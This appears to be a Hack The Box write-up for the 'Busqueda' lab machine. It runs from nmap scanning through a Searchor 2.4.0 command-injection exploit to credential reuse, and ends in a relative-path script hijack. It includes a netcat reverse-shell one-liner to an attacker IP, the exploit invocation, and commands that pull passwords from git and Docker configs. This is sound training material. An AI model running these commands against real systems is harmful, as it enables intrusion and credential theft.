# Busqueda

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/busqueda](https://imagitech.online/writeups/hackthebox/busqueda)

[Machine link](https://app.hackthebox.com/machines/Busqueda)

---

## Machine Information

| | |
|---|---|
| **Name** | Busqueda |
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **Target** | 10.129.94.138 |
| **Attack vector** | Searchor 2.4.0 command injection, credential reuse, relative-path script hijack |

---

## Nmap

```bash
nmap -sC -A 10.129.94.138
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
80/tcp open  http    Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://searcher.htb/
Service Info: Host: searcher.htb
```

Open ports:

```text
22   SSH     OpenSSH 8.9p1
80   HTTP    Apache httpd 2.4.52
```

---

## Task 1: Open TCP ports

**Answer:** `2`

Port 22 (SSH) and port 80 (HTTP) are open. The nmap scan also shows the host `searcher.htb`.

---

## Task 2: URL-generating library

Entering the IP address in the browser redirects to the domain `searcher.htb`, which fails to resolve. Add it to `/etc/hosts`:

```text
10.129.94.138 searcher.htb
```

The footer of the site names the library:

**Answer:** `searchor`

---

## Task 3: Searchor version

The footer reports the version, and the command injection PoC targets the same release:

**Answer:** `2.4.0`

![Burp request to /search with the engine and query parameters](../../../screenshots/busqueda-searchor.png)

The `POST /search` request submits `engine=accuweather&query=hello`, which is where the injection lands.

---

## User Flag

Look up a PoC for code injection in Searchor 2.4.0 and clone it:

```bash
git clone https://github.com/nikn0laty/Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection
cd Exploit-for-Searchor-2.4.0-Arbitrary-CMD-Injection/
chmod +x exploit.sh
```

Set up a listener on port 9001 and run the exploit script:

```bash
nc -lvnp 9001
./exploit.sh http://searcher.htb/ 10.10.14.173
```

```text
---[Reverse Shell Exploit for Searchor <= 2.4.2 (2.4.0)]---
[*] Input target is http://searcher.htb/
[*] Input attacker is 10.10.14.173:9001
[*] Run the Reverse Shell... Press Ctrl+C after successful connection
```

The connection arrives:

```text
Connection received on 10.129.94.138 56970
svc@busqueda:/var/www/app$ ls
app.py  templates
```

Move to the home directory and read the flag:

```text
svc@busqueda:~$ ls
user.txt
svc@busqueda:~$ cat user.txt
9f30…3113
```

---

## Task 6: Cody's password

Enumerating the directory reveals `.gitconfig`, which contains Cody's name and email:

```text
svc@busqueda:~$ cat .gitconfig
[user]
	email = cody@searcher.htb
	name = cody
[core]
	hooksPath = no-hooks
```

Going back to the application directory shows a `.git` directory, and its config contains credentials for the Gitea remote:

```text
svc@busqueda:/var/www/app/.git$ cat config
[remote "origin"]
	url = http://cody:jh1u…we92@gitea.searcher.htb/cody/Searcher_site.git
```

**Answer:** `jh1u…we92`

---

## Task 7: Sudo-enabled Python script

```bash
sudo -lS
```

```text
[sudo] password for svc: jh1u…we92
User svc may run the following commands on busqueda:
    (root) /usr/bin/python3 /opt/scripts/system-checkup.py *
```

**Answer:** `/opt/scripts/system-checkup.py`

---

## Task 8: Gitea administrator password

Get an interactive shell first:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

The checkup script can inspect Docker containers. List them, then read the Gitea container's environment:

```bash
sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-ps
sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect \
  '{{json .Config.Env}}' gitea
```

```text
["USER_UID=115","USER_GID=121",...,"GITEA__database__PASSWD=yuiu…o1uh",...]
```

**Answer:** `yuiu…o1uh`

---

## Task 9: Script called with a relative path

Add `gitea.searcher.htb` to `/etc/hosts` so the internal Gitea instance is reachable:

```bash
echo "10.129.94.138 gitea.searcher.htb" | sudo tee -a /etc/hosts
```

![The Gitea landing page](../../../screenshots/busqueda-gitea-home.png)

Sign in with the administrator credentials:

![Gitea sign-in page](../../../screenshots/busqueda-gitea-login.png)

Open the `scripts` repository:

![The administrator's scripts repository](../../../screenshots/busqueda-scripts-repo.png)

Inside `system-checkup.py`, the `full-checkup` action calls `full-checkup.sh` by a relative path, so Python resolves it from the current working directory.

**Answer:** `full-checkup.sh`

---

## Root Flag

Run the checkup normally to see its output:

```bash
sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup
```

![Output of the full checkup showing running services and PM2 processes](../../../screenshots/busqueda-checkup-output.png)

Create a malicious `full-checkup.sh` in `/tmp` containing a reverse shell, make it executable, set up a listener, and invoke the checkup from `/tmp`:

```bash
echo -en "#! /bin/bash\nrm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.173 9001 >/tmp/f" > /tmp/full-checkup.sh
chmod +x /tmp/full-checkup.sh
nc -lvnp 9001
```

```bash
svc@busqueda:/tmp$ sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup
```

Because the script uses a relative path, the root-privileged Python process executes our `/tmp/full-checkup.sh`:

```text
Connection received on 10.129.94.138 56666
# cd /root
# ls
ecosystem.config.js  root.txt  scripts  snap
# cat root.txt
a40e…441d
```

![You have solved Busqueda](../../../screenshots/busqueda-solved.png)
